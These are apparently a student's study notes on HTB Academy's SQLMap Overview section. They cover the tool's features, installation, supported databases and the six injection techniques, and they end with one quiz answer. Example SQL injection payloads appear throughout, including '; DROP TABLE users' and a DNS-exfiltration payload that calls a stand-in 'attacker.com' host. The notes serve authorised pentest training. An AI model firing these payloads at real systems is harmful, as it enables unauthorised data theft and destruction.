# SQLMap Overview

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Overview

## 1. What is SQLMap?

- Free, open-source pentest tool written in **Python**
- **Automates detection and exploitation of SQL injection (SQLi)**
- In development since **2006**, still actively maintained
- Basic usage:

```bash
python sqlmap.py -u 'http://inlanefreight.htb/page.php?id=5'
```

**What it does on a first run (from the output):**
1. Tests the connection to the target URL
2. Checks for a WAF/IPS/IDS
3. Checks that page content is stable
4. Tests whether the GET parameter (`id`) is dynamic
5. Heuristic test: is the parameter injectable? What is the possible DBMS (e.g. MySQL)?
6. Runs full SQLi tests on the parameter

> ⚠️ **Legal:** Only use on targets you have **prior mutual consent** to test. Illegal otherwise.

## 2. Key Features

| Category | Features |
|---|---|
| Connection | Target connection options |
| Detection | Injection detection, fingerprinting |
| Enumeration | Enumeration, database content retrieval |
| Optimization | Performance tuning |
| Evasion | Protection detection and bypass using **tamper scripts** |
| Post-exploitation | File system access, OS command execution |

## 3. Installation

```bash
# Debian-based (Kali, Ubuntu, etc.)
sudo apt install sqlmap

# Manual install (Linux terminal or Windows command line)
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev

# Run it
python sqlmap.py
```

- Pre-installed on **Pwnbox** and most security-focused OSes

## 4. Supported Databases

SQLMap has the widest DBMS support of any SQLi tool. Main ones:

- **MySQL**, **MariaDB**, **TiDB**, **Drizzle**
- **PostgreSQL**, **Greenplum**, **CockroachDB**, **Amazon Redshift**, **Vertica**
- **Oracle**
- **Microsoft SQL Server**, **Microsoft Access**
- **SQLite**
- **IBM DB2**
- **Firebird**, **Sybase**, **SAP MaxDB**, **Informix**
- Others: HSQLDB, MemSQL, H2, MonetDB, Apache Derby, Presto, Altibase, MimerSQL, CrateDB, Apache Ignite, Cubrid, InterSystems Cache, IRIS, eXtremeDB, FrontBase, Mckoi

New DBMSes are added periodically.

## 5. Supported SQLi Techniques (`BEUSTQ`)

```bash
sqlmap -hh
# --technique=TECH  SQL injection techniques to use (default "BEUSTQ")
```

| Letter | Technique | Speed / Notes |
|---|---|---|
| **B** | Boolean-based blind | Slow-ish; 1 bit per request; most common type |
| **E** | Error-based | Fast; ~200 bytes ("chunks") per request |
| **U** | UNION query-based | **Fastest**; can dump a whole table in one request |
| **S** | Stacked queries | Needed for non-query statements (INSERT/UPDATE/DELETE) |
| **T** | Time-based blind | Slowest; used when boolean-based won't work |
| **Q** | Inline queries | Uncommon; needs a specific app structure |
| – | Out-of-band (DNS exfil) | Advanced; used when others are unsupported or too slow |

Use `--technique=` to limit which ones SQLMap tries, e.g. `--technique=BEU`.

### 5.1 Boolean-based blind

```sql
AND 1=1
```

- Distinguishes **TRUE vs FALSE** responses = **1 bit per request**
- Roughly **7–8 requests per character** (~1 byte) of extracted data
- Comparison is based on: raw response content, HTTP codes, page titles, filtered text, etc.
- **TRUE** = little or no difference from the normal response
- **FALSE** = substantial difference from the normal response
- Most common SQLi type in web apps

### 5.2 Error-based

```sql
AND GTID_SUBSET(@@version,0)
```

- Works if **DBMS errors are returned in the response**
- Uses DBMS-specific payloads that trigger known error behaviour
- Covers: MySQL, PostgreSQL, Oracle, MSSQL, Sybase, Vertica, IBM DB2, Firebird, MonetDB
- Faster than all types except UNION (limited data "chunks" per request)

### 5.3 UNION query-based

```sql
UNION ALL SELECT 1,@@version,3
```

- Extends the original query with results from injected statements
- Requires the query results to be **rendered in the page response**
- **Fastest** type: ideally a whole table in one request

### 5.4 Stacked queries (piggy-backing)

```sql
; DROP TABLE users
```

- Injects **additional statements** after the vulnerable one
- Needed for non-query statements (INSERT, UPDATE, DELETE)
- Platform must support stacking (**MSSQL and PostgreSQL support it by default**)
- Used for advanced features (e.g. OS command execution) and data retrieval similar to time-based blind

### 5.5 Time-based blind

```sql
AND 1=IF(2>1,SLEEP(5),0)
```

- Same idea as boolean-based, but uses **response time** instead of content
- **TRUE** = noticeable delay; **FALSE** = normal response time
- **Considerably slower** than boolean-based
- Used when boolean-based doesn't apply, e.g. injection point is in an INSERT/UPDATE/DELETE with no visible effect on the page

### 5.6 Inline queries

```sql
SELECT (SELECT @@version) from
```

- Embeds a query **inside** the original query
- Uncommon, since the app has to be written in a particular way
- SQLMap still supports it

### 5.7 Out-of-band (OOB)

```sql
LOAD_FILE(CONCAT('\\\\',@@version,'.attacker.com\\README.txt'))
```

- One of the most advanced types
- Used when all other types are unsupported or too slow
- Uses **DNS exfiltration**:
  - SQLMap runs on the DNS server for a domain you control (e.g. `.attacker.com`)
  - Forces the target to request non-existent subdomains (e.g. `foo.attacker.com`)
  - `foo` is the SQL response data; SQLMap collects these requests and reassembles the result

## 6. Quick Speed Ranking

```
UNION  >  Error-based  >  Boolean-based blind  >  Time-based blind
(fastest)                                          (slowest)
```

## 7. Key Takeaways

- SQLMap = automation for **detecting + exploiting** SQLi across many DBMSes
- Default technique set is `BEUSTQ`; tune with `--technique`
- Technique choice depends on **what the app returns** (data, errors, content differences, timing)
- Stacked queries are needed for **non-query statements**
- OOB (DNS exfil) is the fallback when everything else fails
- Always have **authorisation** before testing

## 8. To Revisit / Practice

- [ ] Run `sqlmap -hh` and read through all options
- [ ] Practice `--technique=` with a single type at a time on a lab target
- [ ] Compare how long B vs T takes on the same target
- [ ] Look into tamper scripts for WAF bypass
- [ ] Try OOB / DNS exfiltration in a lab setup
- [ ] Add a short entry to resume once the module is finished

Question 1
What's the fastest SQLi type?
Answer : UNION query-based